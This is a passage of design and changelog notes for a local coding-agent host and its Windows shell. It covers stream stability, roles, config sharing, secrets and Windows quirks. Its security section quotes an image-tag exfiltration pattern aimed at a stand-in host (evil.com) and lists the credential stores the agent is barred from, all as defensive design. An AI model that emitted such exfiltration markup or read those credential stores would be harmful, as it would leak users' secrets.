  for exactly that reason, and both have a test with a library that prints.
- **Refuse rather than guess, in both.** `str(None)` is `"None"`, so a function falling through its
  branches would key every affected person's configuration to the same word, silently and
  identically. A credential missing the field asked for names the fields it *did* return — an
  empty password reaches the gateway and comes back as "your credentials are wrong", sending
  somebody to check something that was never sent.
- **The credential traceback is deliberately withheld**, unlike the identity one. Credential code
  fails with the value in its hands — a library echoing what it received, an assertion printing a
  comparison — and that string is on its way to a screen and a log. A test plants a password in an
  exception and asserts it does not come back.
- **A five-second cache.** One turn resolves the same credential several times (auth, refresh,
  retry) and an interpreter per resolution would be felt; five seconds covers a turn and expires
  long before a rotation matters, which keeps §15's "fetch at request time" honest rather than
  nominal.
- Identity resolution is **not** authorisation. The bearer token still decides who gets in, exactly
  as in `SingleUserIdentity`: conflating them would make a function returning a name a way past
  the door. A failure does not stop the server either — these reach libraries that are not always
  up, and the banner says which user was resolved, or names the error.

**Still missing, and asked for:** making this a *mandatory setup step before providers*, in the
Python tab. The mechanism is done; the UI is not. Note the gap in shape, too — the file is named
by an operator flag today, so a UI that writes it would also need a conventional default path
(under `dataDir`) for the flag to become optional.

### The Node host's stability, and four ways a reply could vanish (2026-09-11)

Reported together from a Linux server: the model list said "Loading…" for ever, Test Connection
said "Testing…", Save closed its dialog and saved nothing, and the UI said disconnected every few
minutes until the server was restarted. Four separate defects, and between them they explain all
of it. `apps/host/src/streamResume.test.ts` drives a **running server** rather than asserting
about source, because every claim here is about behaviour across two connections and a gap.

- **A session must outlive the event stream carrying it.** `/api/events` built a whole session —
  bridge, MCP connections, Python worker, schedule timer — after disposing the previous one, and
  the client reconnects one second after any drop, in a loop. **This is the bug the extension
  already fixed once** (§19: the bridge was created per `resolveWebviewView`, so hiding the panel
  destroyed the conversation). A stream now *attaches* to a session. Replies produced while
  nothing is attached are buffered, bounded, and flushed on reconnect — previously written into a
  dead socket, which is a control that spins for ever.
- **A rejected POST must be reported.** `fetch(...).catch(...)` fires only for a *network* error;
  401, 403 and the server's own 409 all resolve happily and were dropped on the floor. That is
  "Save closed the window and saved nothing" exactly. A 409 is retried — it only means the stream
  is not up yet — and every other status is surfaced with the server's reason.
- **The client had the same window, one layer up, and the retry hid it** (0.46.0). Reported from a
  remote server *running the build that had already fixed the server half*: no light/dark control,
  an empty Agents tab, a model list loading for ever. `connect()` starts the event stream without
  awaiting it — `void this.listen()` — so it resolves, the UI mounts, and its five startup requests
  race the stream. Measured against the published build on loopback: the stream opened **51ms**
  later and the first request was still refused. The 409 retry bought about two seconds, which is
  enough on loopback and not enough over a proxy, and past that the requests are gone — `settings`
  among them, which is the message `choosesTheme` rides on. **So "there is no dark mode option any
  more" had two independent causes with one symptom, and fixing the first left the second looking
  like a stale cache.** Messages posted while no stream is open are held and released in order,
  which closes it for a mid-session drop too. A queue rather than awaiting the stream in
  `connect()`, because waiting trades a missing control for a blank page.
- **A request with no deadline cannot fail, and something that cannot fail cannot report.** A
  connect to a host that *drops* packets rather than refusing them waits for the kernel, and a
  spinner is indistinguishable from a slow answer. `withHeadersDeadline` bounds the wait for
  response *headers* and **never the body** — a streamed completion legitimately takes minutes, so
  a deadline on the whole exchange would cancel long generations, a worse bug than the one fixed.
- **Two ways the process could hang or die**: `server.close()` waited on an event stream that never
  ends, and a `write` to a departed socket emits an error event that with no listener ends the
  process. A server that dies when a browser tab closes is not stable.
- **The session must exist before the response headers go out.** A streamed `fetch` resolves for
  the client the moment headers arrive, so the page sends its opening requests immediately — and
  while the session was built *after* writing them, the first POST of every page load landed in a
  window answered `409 No event stream open`. **That is what "there is no dark mode or light mode
  option any more" was**: `choosesTheme` rides on the settings reply, the request for it was
  refused, and the client dropped the refusal silently. Found by running the built server and
  printing what the UI is told — and the probe that found it was itself posting without checking
  its own status, which is the same mistake one layer up. A window the server can simply not have
  beats one the client recovers from.
- **The expert probe is skipped entirely in profile mode.** It spawned a `claude` that was never
  going to be there, on every panel open, to fill fields the panel no longer renders — and
  reported `available: false` with a reason about a CLI the user was never offered.
- **SSE needs `Cache-Control: no-transform` and `X-Accel-Buffering: no`.** A proxy that buffers a
  response holds every event until it has "enough", which for a stream is for ever. Neither is
  needed on loopback, which is exactly why their absence survived until this ran on a server.
  **The test found a live bug on its own**: `securityHeaders()` sets its own `Cache-Control` and
  object spread is last-one-wins, so the header added *before* it was silently dropped. Only
  reading the real response showed that.

### Admin and user modes — **`apps/host` only** (2026-08-2x)

User-requested, and the scope fence is theirs and explicit: *"this is only for node version"*,
*"i dont want this seperation of admin to be reflecting in vsix"*. The VS Code extension has one
user who owns their own machine; a role split there would be theatre.

- `light-code --admin` prints a second, separate URL. The assumption the user granted is that
  **only admins can reach the admin URL** — the split is an operator control, not a defence
  against someone who already has the admin link.
- **`apps/host/src/roles.ts` is an allow-by-omission list, deliberately.** A settings message
  added later must default to *restricted*, so `isAdminOnly` also applies a prefix rule
  (`save*`/`delete*`/`set*` is admin unless listed as personal). A deny list would silently
  admit every new control.
- What it covers mirrors invariant 5 almost exactly: the shared provider set and the default a
  new user inherits, MCP servers, Python, search connections, schedules, read roots, the
  dispatcher. A second user on a shared box is the same threat as a hostile repository arriving
  through a different door.
- What is deliberately *absent* is as considered: appearance, mode, the per-chat expert budget
  and the message being typed are personal. An admin has no business owning them.
- **A user's own profiles are theirs** — a reversal of the first draft, which froze all of
  `profiles`. The threat invariant 5 is about is one party repointing *another's* gateway, and a
  per-user profile cannot do that: someone bringing their own key spends their own money against
  a host they chose.
- **Session variables**: user-level and admin-level, both exposed to a session as environment
  variables, **admin wins on collision**. They live in `variables.json`, not `config.json` — the
  zod schema strips unknown keys, so putting them in the config file meant the next unrelated
  save deleted them. There is a test asserting that stripping, so the reason stays visible.
- **A normal user's tool or skill goes to a review queue** (`reviewQueue.ts`); only an admin
  approves. §13 requires approval showing the source, and on a shared server the person who can
  give that approval is not the person who asked for it.
- **None of this makes multi-user hosting safe.** The agent still runs as the service account,
  so this is not privilege isolation and `docs/hosting.md` still says hosting is only appropriate
  where every user is already trusted with everything every other user can reach. **Do not soften
  that because roles now exist** — they lock down configuration, not execution.

**The browser picks its own theme** (0.26.0). Dark mode existed and followed
`prefers-color-scheme`, which follows the **browser's** appearance setting rather than the
operating system's — a corporate Edge pinned to light shows a light UI on a dark Windows, with no
way to change it. `ui.theme` (`system`/`light`/`dark`) is offered only where `choosesTheme` is
true, i.e. where the host has no theme of its own; inside VS Code the editor's theme is the answer
and a second control would fight it. Mirrored to localStorage so a reload paints on the first
frame rather than flashing light.

**Two role gaps closed at the same time** (0.25.0). `apps/host/src/roles.ts` catches
`set*`/`save*`/`delete*` and lets other verbs through, which is the net working as designed — but
`openStandingSkill` (`open*`) writes a skill that, on a shared server with one workspace, is prose
injected into *every* user's prompt, and `measureExpertCost` (`measure*`) spends the server's
credit. Both are admin-only now, each pinned by a test rather than left to the prefix.

**`--guide` serves the operator documentation as a web page**, not as terminal output. It bakes
`docs/hosting.md` into the bundle at build time (`guideHtml.ts`), so there is no network fetch
and invariant 4 holds. Note the renderer works on CRLF input: `.` in a JS regex does not match
`
`, and the markdown file is CRLF, so the first version silently rendered no headings at all.

**`scripts/smoke-test-npm.mjs` is the VSIX smoke test's counterpart and exists for the same
reason.** It packs the tarball, installs it into an empty directory with plain `npm`, and
runs it. A workspace hoists every dependency and links every sibling, so `@light-code/core`
listed as a `dependency` — it is bundled, and unpublished — would break every real install
while passing every local check. Run `pnpm verify:npm` before publishing.

Two decisions worth not relitigating:
- **SSE + POST, not a WebSocket.** A WS upgrade is *not* subject to CORS, so origin
  enforcement has to be hand-written in the upgrade handler and a mistake there is silent.
  Two ordinary HTTP requests get the browser's own rules for free. `EventSource` is unusable
  because it cannot set an `Authorization` header — the token would have to travel in the
  query string, which is exactly what the fragment handoff exists to avoid. A streamed
  `fetch` can set headers, so that is what the client uses.
- **Identity is a seam from day one.** `IdentityProvider` returns a `Principal`, and every
  store is keyed by `Principal.id`, so config, secrets, task history and spilled tool
  results are already per-user. Adding SSO changes who the principal is and nothing else.

**Multi-user hosting is NOT safe yet, and the gap is not the code.** The agent runs shell
commands and spawns MCP servers as **the service account**, so SSO buys attribution and
storage isolation but *not* privilege isolation: on a shared server any user can have the
agent read any file that account can reach, including another user's `secrets.json`. The
real fix is one OS account or container per session, with the server as a supervisor. Until
that exists, hosting is only appropriate where every user is already trusted with everything
every other user can reach. `docs/hosting.md` states this in those terms; do not soften it.

The original specification follows, kept because it is what was built against.

`npx light-code` starts a local Node server and opens the system browser. Same core, same
`packages/ui`, served over HTTP rather than loaded into a webview.

**A localhost server that reads files and spawns shells is a genuine attack surface** — any
page the user has open can send requests to `127.0.0.1`. Required, not optional:

- Bind literal `127.0.0.1` (not `localhost` — resolution varies and can dual-stack), port `0`.
- **Two-stage token handoff**: launch URL carries a single-use ~10s handoff token in the
  fragment; page POSTs it to `/api/session` for a session token; page calls
  `history.replaceState` to strip the fragment. Long-lived tokens must never be in a URL.
- **Bearer header, not a cookie.** Cookies are attached automatically, which is exactly
  what CSRF exploits.
- **Validate `Origin`** (CSRF) **and `Host`** (DNS rebinding) on every request. Rebinding
  passes the Origin check — the Host header is what catches it.
- **WebSockets are not subject to CORS.** Reject foreign origins in the upgrade handler
  manually. Token via `Sec-WebSocket-Protocol` or a mandatory first message with a 2s
  timeout.
- **Strict CSP**: `default-src 'none'; script-src 'self'; img-src 'self' data:;
  connect-src 'self'; frame-ancestors 'self'; base-uri 'none'; form-action 'none'`.
  *(`frame-ancestors` was `'none'` as originally specified and is `'self'` since 0.68.0 — see
  `apps/host/src/security.ts` for why same-origin framing is not the attack it guards against.)*
  The `img-src` and `connect-src` restrictions block the classic exfiltration trick where
  model output contains `<img src="https://evil.com/?d=...">`.
- Sanitize markdown rendering (DOMPurify, no raw HTML, `rel="noopener noreferrer"`).

Also needed: a non-`SecretStorage` backend (DPAPI via native module on Windows, `security`
on macOS, libsecret on Linux, restricted-permission file as fallback) — which is why
`SecretStore` is async and reports its backend.

Electron only if the browser version proves insufficient. `npm` distribution of native
binaries, if ever needed, uses the platform-specific `optionalDependencies` pattern
(as esbuild and swc do). RPM/deb/AppImage are electron-builder CI targets, not a decision
to make now.

---

## 14b. Fire Code (0.1.0)

Asked for as: one Windows UI for every codebase the user has open in separate VS Code windows; point
each at its existing Light Code config or a new one; agents keep working in the background while
another chat is on screen; very fast; installed with `npm i -g`; Windows only. `apps/sun`.

**Rust for the window, not for the agent.** The question asked was "should this be Rust". The shell
is: `native/` is wry + tao (what Tauri is built on, without Tauri's config machinery) over WebView2,
1.3 MB, starting instantly. The agent is not rewritten: everything Light Code does is ~100k lines of
TypeScript, an agent spends its time waiting on a model, and a rewrite would lose features for no
speed. **Parallelism comes from processes**: each codebase runs its own Node host
(`--workspace --data-dir --config-file --secrets-file --print-url --desktop-notify
--allow-frame-ancestor http://sun.localhost`), so one busy agent cannot slow another and a crash is
contained. The pane is the host's ordinary browser UI in an iframe, kept mounted while hidden
(`visibility`, not `display`), so switching is instant and nothing pauses.

- **A Windows job object per codebase**, created with KILL_ON_JOB_CLOSE. Stopping a codebase ends its
  MCP servers, Python worker and commands with it (§16's process-tree rule), and if Fire Code is killed the
  OS closes the handles and every agent goes too. The same job is the memory meter. Verified by the
  smoke test: kill the window, no Node process for that home survives.
- **Config: Link, Copy or New**, and the host is always given `--config-file`, so Fire Code knows the file
  without knowing the host's per-user hash. Link uses e.g. the VS Code extension's `config.json` in
  place; both apps write it atomically and the 0.122.1 unknown-key pass-through covers version skew.
  **VS Code's secrets cannot come across** (its SecretStorage is encrypted for VS Code), and the UI
  says so rather than half-importing. Secrets live in one `secrets.json` for every codebase, so a key
  is entered once; `FileSecretStore` now re-reads a file another process changed and merges from
  disk before every write, or two codebases saving keys would drop each other's.
- **Embedding needed two host changes, both narrow.** The frame's first navigation is
  `Sec-Fetch-Site: cross-site` (sun.localhost → 127.0.0.1) and was refused: `isAllowedFrameNavigation`
  lets exactly a framed GET through, never `/api/`, and only when an ancestor is named. And the
  client posts only a state word (idle/busy/attention), a shortcut, or an accent to its embedder's
  origin — never text or paths. Shortcuts are forwarded because focus lives in the frame.
- **Appearance is Fire Code's, applied without writing config.** The client rewrites the incoming
  `settings` message (theme, accent, `appearanceFrom`, `accentInherited`) rather than saving: a
  linked config is the VS Code extension's, and a window's look has no business changing it. A
  codebase may keep its own accent — chosen in its own Appearance tab, intercepted on the way out
  (`setOutgoingFilter`) and stored in Fire Code's state, not the config. Role colours stay the pane's. The
  window and taskbar icon are drawn in the accent on a canvas and handed to Rust; the exe's own icon
  is fixed at build and stays orange.
- **`notify` reaches the desktop.** `HostServices.desktopNotify` (absent in the extension, so nothing
  changes there) is called by the notify tool only — never by the bridge's own status toasts — and the
  host prints it as a `light-code-notify:` line Fire Code turns into a Windows notification under its own
  AUMID (registered in HKCU, no admin). Finished and needs-approval notifications come from the pane's
  state word when that codebase is not on screen.
- **Sleep, not swap.** Idle codebases (default 30 min) are stopped to free memory and restarted on
  click; never while busy or waiting, never the one on screen.
- **Fire Code keeps the schedule timetable** (0.5.1). It reads each codebase's `schedules` (an object keyed
  by id - 0.1-0.5 read it as a list, saw nothing, and slept codebases whose jobs then never ran) and
  starts the first chat a minute before the soonest `nextRunAt`, asleep or never started. The host
  then runs the job as it always has, overdue included. Kept awake while a run's claim file exists or
  another run is within ten minutes; otherwise back to sleep two idle minutes after a schedule wake.
  Extra chats get `--no-schedules` (`HostServices.runsSchedules: false`), because every chat is its
  own host and each ran the same job. **Their Schedules tab says so** (`SchedulerStatus.elsewhere`, 0.161.0):
  it used to say "not running - nothing will fire", and its Restart started a timer there, overriding the
  flag - reported as "the scheduler was stopped and started after a restart". Restart is a no-op there now. **Verified live**: woken before due, ran on time, slept again.
- **Automatic restart** (`restart.rs`, `Settings.auto_restart`, **on by default since 0.183.0**, saved as `restartStoppedAgents` because every older state file holds `autoRestart: false` unasked; Fire Code 0.178.0, Fire Open Code 0.3.54, asked for):
  only an unexpected `HostEvent::Exited` plans one (3 s, 15 s, 60 s; three in ten minutes, then it waits; a Restart by
  hand clears the count), run by `restart_tick`. A crashed chat now starts with `--eager-session` however it is
  restarted, so a hidden chat resumes its turn. Fire Open Code: OpenCode 1.x ending with an error and 2.x's server
  ending (`server_gone`) plan one too; OpenCode's own cut-off reply is not resumed.
- **Install copies files and nothing else.** No install scripts, no dependencies: the reason Electron
  fails at the office is its postinstall download. The package carries the exe, the host built from
  the same commit, rg.exe (`LIGHT_CODE_RIPGREP`, so `@vscode/ripgrep`'s GitHub download is never
  needed) and `source.zip`. `scripts/smoke.mjs` fails if a script or dependency is ever added.
- **One instance per data folder** (named mutex); a second launch brings the window forward. Rust is
  pinned to 1.86 with the fallback resolver (`.cargo/config.toml`) so it builds on the toolchain a
  machine has.
- **Reach anywhere** (`--reach-anywhere`, Fire Code's Settings, on by default; `ToolExecutionContext.reach`).
  Reads go anywhere with no folder prompt - they follow the ordinary read approval exactly as inside
  the workspace. Writes go anywhere, but the write tools mark their diff `outsideWorkspace` and
  `decideFromPolicy` never auto-approves one (checked right after `ALWAYS_ASK_TOOLS`), the prompt hides
  "Always allow" and says Rollback cannot undo it - checkpoints cover only the workspace. A floor no
  setting lifts, `fs/reach.ts`: credential folders and files (SSH, cloud CLIs, Windows credential and
  vault folders, browser logins, Light Code's and Fire Code's own stores, key/cert extensions) are never read
  or written, and Windows/program folders are never written. The configured deny list (invariant 6)
  is checked first as always. Single-user only: refused with `--server`. **Known gap**: a write whose
  preview *threw* would degrade to a text preview and fall to the ordinary edit policy; neither write
  tool's preview can throw today.
- **`fire-fs`, the parallel Rust helper** (`native/src/bin/fire_fs.rs`, `--fast-fs`): JSON in, JSON out,
  read-only by construction (it has no write operation). `ignore`'s parallel walker for folders;
  big files split into line-aligned ranges per core, newlines counted with `memchr`, regex search per
  range with offsets so line numbers are exact; `csv`/`calamine` tables filtered and grouped with
  `rayon`. Four tools in `tools/fastFs.ts` (`find_files` find/summary/duplicates, `read_many_files`,
  `big_file` inspect/lines/tail/search, `query_table`), registered only when the host names the helper.
  Every path goes through `resolveToolPath` first; the walker never enters `SECRET_FOLDERS`; results
  are filtered again. Measured: a 100 MB, 2-million-line log inspected in 0.37 s and searched in 0.24 s;
  1 million CSV rows filtered, grouped and summed in 1.0 s (process start included).
  `ignore` is pinned to 0.4.23: later releases use let-chains while still claiming an older Rust.
- **SQLite in `fire-fs`** (`src/sqlite_read.rs`, op `sqlite`, tool `query_sqlite`; Fire Code 0.15.0). Asked for
  with two hard rules, both enforced structurally. **Never creates**: the file must exist and start with
  SQLite's signature (a zero-byte file is refused - SQLite would treat it as an empty database), it is
  opened by URI with `mode=ro` and never `SQLITE_OPEN_CREATE`, and `SQLITE_LIMIT_ATTACHED` is 0 so ATTACH
  cannot open or create a second file. `temp_store=MEMORY` so nothing is written anywhere.
  **Never blocks**: a rollback-journal database is opened `immutable=1` (no locks at all), guarded by a
  fingerprint (header change counter, size, mtime, hot-journal magic) before and after - retried, then
  returned `consistent: false`, never silently. A WAL database with WAL data must be a normal read-only WAL
  reader (immutable ignores the WAL and would miss commits); WAL readers never block writers.
  `a_reader_here_never_stops_a_writer_committing` uses a writer with a zero busy timeout, and fails when
  `immutable=1` is removed - checked. **No mmap**: on Windows a mapped file cannot be truncated, so a
  vacuum by the owning application would fail.
  Parallel: rowid ranges (4 per core), each on its own connection, filtering and grouping in SQLite and
  merging in Rust. Three things cost the first version its speed, each measured on 5M rows: SQLite's
  global memory-statistics mutex (`SQLITE_CONFIG_MEMSTATUS` 0 + `MULTITHREAD`, set once before init),
  per-range temp B-trees in temp *files* (`temp_store=MEMORY`), and computing every aggregate slot when
  only `sum` was asked. Result: 2.3-3.3x on heavy work (multi-column groups, text across every column),
  ~1.1x on a light filtered count, which is bound by reading the file. `rusqlite` 0.40 `bundled`.
- **Several chats per codebase** (0.4.0): tabs, each its own host on the same folder and settings,
  with stale-read refusal and per-file rollback - §12z.
- **Chat pages unload while hidden and idle; a codebase's chats share checkpoints, venv and index bookkeeping** - §12ah.
- **Not in Fire Code**: editor pickers, exactly as in the Node host. **The debug-session tool now is**
  (0.166.0): `createRelayDebugReader` asks every VS Code window over the Copilot relay (`op: 'debug'`) and
  prefers a session paused at a breakpoint; VS Code starts the relay and its output tracker at activation,
  whether or not Copilot exists. **IntelliJ/PyCharm debug sessions** (2026-12-10): the plugin's `LightCodeDebugRelay`
  reads `XDebuggerManager` (paused session first) and serves the same snapshot and `debugEvaluate` on 127.0.0.1 with
  a token, recorded in `%LOCALAPPDATA%\light-code\ide-debug` (never the model relay's folder); the relay readers ask
  both. Compiled against 2023.2; **not run against a live IDE debugger**.
- **A stopped agent says why, and its log survives Restart** (Fire Code 0.79.0, host 0.181.0, reported: the
  agent stopped often and `host.log` held only startup lines). `open_log` moves the last run to
  `host.previous.log` on every start, so one Restart hid the crash and two erased it. On an unexpected exit
  Fire Code copies the log to `crashes/host-<UTC stamp>.log` (newest ten, `host::keep_crash_log`), names the
  exit code in words (`describe_exit`: OOM abort, access violation, killed from outside) and any Node report
  from the last two minutes. The host, under `--control-stdin` only, sets `process.report.reportOnFatalError`
  into `<data dir>/crash-reports` (the only account of a V8 out-of-memory death), logs node version and heap
  limit at start, `[memory]` every ten minutes with a warning at 80% of the heap, and "exiting through Node
  with code N" - its absence means a native crash or a kill. `crashDiagnostics.test.ts` runs a real OOM.
  Skill issues are logged only when the list changes (a bucket sync reloaded and re-logged them every time).
  **The office crash's cause is still unknown**; this exists so the next one names it.
- **Two Fire Code-only ways an agent died or froze** (Fire Code 0.113.0, host 0.215.0, asked: "why is Light Code stable in VS Code and the agent keeps crashing in Fire Code"). (1) `host.rs` read the host's output with `lines().map_while(Result::ok)`, which ends the reader thread at the first line that is not UTF-8; nothing read the pipe again, so the host's writes blocked or failed. `lossy_lines` reads bytes and decodes lossily (`reader_tests` shows the old reader stopping). (2) `Command::new("node.exe")` with PATH set on the command is looked up on the **child's** PATH on Windows, so a Settings -> Environment folder or a startup script carrying its own node.exe changed which Node ran the agent; `resolve_node` resolves on Fire Code's own PATH first. The host's `[diagnostics] node` line now names `process.execPath`, and the tail keeps it pinned for the stop message. **The office crashes' cause is still not known** - neither of these is proven to be it; the kept `crashes/host-*.log` and the stop message are what to ask for. In VS Code the agent runs in VS Code's extension host on its built-in Node, which nothing else stops; in Fire Code each chat is a separate `node.exe` from PATH.
- Fire Code's version lives in `npm/package.json` and `native/Cargo.toml`; `build.mjs` refuses a mismatch
  (and 66).

**Verified on Windows 11 by running it**, including screenshots of light, dark, both accents and the
Add dialog, and `scripts/smoke.mjs` installing the tarball with plain npm. **Not verified**: Windows
10, a machine without Node on PATH outside npm, notifications being clicked (they were not driven),
and a long session with sleep and wake cycling.

---

## 15. Config and secrets

### Config

**Core owns the config file, not VS Code.** One JSON file per scope, read/written through
the `Config` interface. The host supplies the path (`globalStorageUri` for user scope,
`.lightcode/config.json` for workspace). The settings UI is a front-end over that file, so
the Node host later gets the same UI for free.

Expose only a couple of things in VS Code's own settings (config path override, log level)
so the extension still feels native.

- **One schema** (zod) used by both the UI and the file loader, so a hand-edited file and a
  UI save fail identically. Field-level errors inline.
- **Scope is visible in the UI.** User-scope-only fields (invariant 5) must not offer a
  workspace toggle, and if found in workspace config, show an "ignored (user-scope only)"
  badge rather than dropping them silently.
- **Live reload** — watch the file so hand-edits and UI edits behave the same.
- **Import/export** with secrets stripped and cert paths preserved. Colleagues will want to
  share a working gateway config. **Selective since 0.97.0 — see below.**

### Sharing a config with the team (0.97.0)

Requested so a working setup can be handed round: export, import, *"secrets can be left blank so
that team members can update that alone by themselves"*, with a chooser on the way out and a
summary on the way in. Export already existed and wrote the whole file; `config/share.ts` owns the
section table and both directions now go through it.

- **A section list, not a file.** Two reasons, and they are different. Some of a config is about
  one *machine* — `certDir`, `filesystem.readRoots`, `python.venvPath` — and lands on the other
  one pointing at nothing. Some of it is nobody else's business. A chooser turns both into a
  decision the exporter makes visibly rather than a surprise the importer finds.
- **`approvals` is absent from the table entirely, not offered and unticked.** It records which
  shell commands have been approved in which workspace, so importing somebody's pre-approves
  commands on your machine that you have never read — invariant 5's own threat, arriving through
  a file a colleague sent rather than through a repository. A checkbox saying that is a checkbox
  somebody eventually ticks. `workspaces` and `identity` are out for smaller but real reasons.
- **The export is built by copying in what was chosen, never by deleting what was not.** A
  delete-based version exports any key nobody has thought about yet, so over the life of the
  schema the default drifts towards sharing everything. `share.test.ts` reads the schema's own
  keys and fails when one belongs to neither the section table nor `NEVER_SHARED` — the decision
  has to be made rather than defaulted into.
- **A section is replaced, never merged.** Merging two lists of providers has no answer to "is
  this the same entry as that one", and any answer it invented would duplicate everything on a
  second import or overwrite an entry the two happened to share an id for. Take theirs or keep
  yours, and the panel says so.
- **Import previews before it applies.** It used to read and save in one act, so the first sight
  of what a colleague's file held was your settings already replaced. `previewImport` opens and
  validates; nothing is written until the chooser is confirmed, and the preview's path is handed
  back so nobody picks the file twice.
- **Credentials are named, not counted.** Both directions render the same list from the same
  function: on the way out "they will need to enter", on the way in "you will need to enter".
  Names only — an export has never held a value (§15) — and this says which pointers will land
  with nothing behind them. The embedder is deliberately absent from that list: it names a
  *profile*, whose key is already listed under Providers, and saying it twice sends somebody
  looking for a credential that does not exist.
- **The search section strips the three names that identify a person, and an import preserves
  them.** `embedder.indexName`, `retrieval.skillsIndex` and `retrieval.docsIndex`. This is the
  case the whole feature is *for* — a colleague joining a team skills pool needs the store, the
  alias, the embedding model and its width, all of which must match — and the index names are the
  one part that must **differ**, because §12g requires everyone to publish to their own
  collection. They sit inside the same two keys, so sharing the section would have pointed the
  importer at the exporter's index; the symptom is somebody's skills vanishing when a colleague
  reindexes, a long way from anything they changed. The aliases are deliberately *not* stripped:
  those are the team's names and are the point of sending it. `stripPath` copies on the way down,
  because assigning config values by reference means deleting in place would take the exporter's
  own index name with it.
- **An import posts every panel's data, not just the providers.** Before this, importing anything
  but providers left every other tab showing what was there a moment ago until Settings was
  reopened — which reads exactly like the import having silently done nothing.

**Config writes are atomic and serialised. This is not a detail (added 2026-09-01, from a real
corruption).** A user's `config.json` was destroyed while the junior assessment was saving, and
the visible symptoms were "the expert is no longer detected", "my approvals are being asked
again" and "my skills are gone" — three unrelated-looking reports from one broken file, which
only hand-editing JSON could repair.

Two causes, both structural:
- **`fs.writeFile` straight onto the live file.** It truncates first, so anything that
  interrupts it leaves invalid JSON. Every read then throws, and because `save` reads before it
  writes, the product cannot even repair itself. `ConfigStore.write` now writes a sibling and
  renames, which is one filesystem operation: the file is the old contents or the new one.
- **`save` is read-modify-write with an `await` in the middle.** Two concurrent calls both read
  the old contents and the second discards the first. `ConfigManager` serialises per scope.

And because neither guarantee covers a machine losing power: **a file that will not parse is
restored from the last good copy**, the damaged one is moved aside rather than deleted, and the
user is told. The backup is written *after* the live file and from the same contents, so it
exists from the first save rather than the second. **A hand-edit that merely fails validation
still throws** — that is a mistake the user just made in a file they are looking at, and
silently reverting it would be worse help than naming the field.

**The rename is retried on Windows** (0.125.0, reported: "sometimes saving gives EPERM with the
config name"). Windows refuses a rename over a file another program has open — another window, a
watcher, antivirus, OneDrive — with `EPERM`/`EACCES`/`EBUSY` for that moment. `replaceFile` in
`platform/node/replaceFile.ts` retries those codes for about three seconds (graceful-fs's answer),
removes its temporary on final failure, and says which file and why. **Every temp-and-rename save
goes through it**; the quarantine rename of a damaged config deliberately does not, because the
helper deletes its source on failure and that source is the user's broken-but-kept file.

The same reasoning applies to any other file this product owns. `taskStore`, `fileSecretStore`
and `reviewQueue` already wrote temp-and-rename; config was the one that did not.

### Secrets

Secrets are: provider API keys, Apigee `client_secret`, cert passphrases, MCP server env
values, and issued OAuth tokens. **Not** secrets: base URLs, cert *paths*, model names,
`uvPath`.

- **VS Code:** `SecretStorage` (DPAPI/Keychain/libsecret). Config holds **references** only:
  `{ "apiKeyRef": "profile:gateway:apiKey" }`. Namespace keys so deleting a profile
  reliably deletes its secrets — orphans otherwise accumulate invisibly.
- **Write-only across the bridge** (invariant 7). UI renders "Set — replace?", never a
  masked value round-tripped from the host.
- **Never in the config file, never in exports, never in logs.** A single redaction helper
  applied to all logging and error paths, keyed on known secret values plus patterns for
  `Bearer` tokens and `sk-`-style keys. HTTP libraries love to echo request headers.
- **Fetch at request time**, cache within a request, drop after. Failure to resolve a ref
  produces "credential missing for profile X — reconfigure", not an unauthenticated request.
- **Never in the Python or MCP environment** unless that server was explicitly configured
  to receive one.
- Deletion is real. Provide "clear all stored secrets".
- The UI states which backend is active. Do not imply keychain-grade protection when it's a
  file.

### Audit log

Append-only: every tool execution (timestamp, tool, arguments, approved/auto) and every
token acquisition (timestamp, endpoint, success, expiry — **never the token**). Cheap to
build, invaluable for trust, debugging, and enterprise review.

---

## 16. Windows

Primary development platform. These are silent-failure sources, not preferences.

- **Line endings** — see §7. `.gitattributes` with `* text=auto eol=lf`;
  `core.autocrlf=input`.
- **Path confinement** must resolve symlinks *and* compare case-insensitively:
  ```js
  const real = await fs.realpath(requested)
  const norm = s => process.platform === 'win32'
    ? path.resolve(s).toLowerCase() : path.resolve(s)
  if (!norm(real).startsWith(norm(root) + path.sep)) throw new Error('outside workspace')
  ```
  Prefix-matching the *unresolved* path is the classic bug. Also handle drive-relative
  paths (`C:foo`), UNC, `\\?\` prefixes, and 8.3 short names.
- **Spawning `.cmd`/`.bat`** — `uv`, `npx`, `pnpm` are shims on Windows. Node requires
  `shell: true`, which reintroduces argument-injection risk. Resolve to the real `.exe`
  where possible; keep a hardcoded allowlist of spawnable shims; **never interpolate
  model-supplied strings into a shell-spawned command line.**
- **Process termination** — `child.kill()` does not kill grandchildren. Use
  `taskkill /PID <pid> /T /F` or a Job Object. Without this you leak orphaned processes
  constantly.
- **Shell** — `pwsh` if present, else `cmd`, configurable. PowerShell 5.1 does not support
  `&&`; PowerShell has its own chaining and subexpression syntax. Hence no command
  auto-approve on Windows in v1.
- **venv layout** — `.venv\Scripts\python.exe`, not `bin/python`. Behind a helper from day one.
- **Config paths** — `%APPDATA%\light-code\`. Use `env-paths`, don't hand-roll.
- Long paths and Developer Mode enabled; Defender exclusions for the repo and pnpm store.

---

## 17. Conventions

- TypeScript strict. No `any` without a comment justifying it.
- Vitest. ESLint flat config + Prettier. Changesets for versioning.
- esbuild for the extension bundle.
- Conventional commits.
- **Errors are for humans.** Every user-facing error names what failed, which file or host
  was involved, and what to do next.
- Prefer fewer, more general tools over many narrow ones — it directly reduces context cost
  and improves selection accuracy.
- New platform-specific behaviour goes behind an interface (§4), not inline.
- **A control that can be disabled says why on hover** (asked for by the user, 0.163.0). In
  `packages/ui` write `{...disabledWhen([condition, 'reason'], …, { enabledTitle })}`
  (`disabledWhen.ts`), one sentence per condition, first that holds wins;
  `disabledReasons.test.ts` reads every `.tsx` and fails on a `disabled={…}` element with no `title`.
  Fire Code's `shell.js` uses `why(node, reason | undefined)`, which remembers the control's own title.
  A reason names what to do where it can ("Save a team pool name first (step 1)"), not just "disabled".
- **A new chat with a handoff** (`agent/handoff.ts`, `handleHandoff`, 0.166.0, asked for: compaction
  "dilutes the chat", so start clean from a handoff the agent writes, with progress so it never looks hung).
  The model writes the narrative (goal, done, decisions, state, open questions, next steps) from a capped
  transcript - start kept, as much of the end as fits, one retry at half size if the model still refuses the
  length. **Facts are not left to the model**: every user message verbatim (newest kept if they do not all
  fit), and files read/changed and commands run from the actual tool calls, `call_tool` unwrapped. The new
  chat opens with the handoff as its first message; the old one stays in History. `handoffProgress` is
  posted at each phase and every 200 ms while writing; Cancel aborts the stream, and a failure leaves the
  chat untouched. `handoff.test.ts` (host) drives it end to end against a stand-in model on loopback.
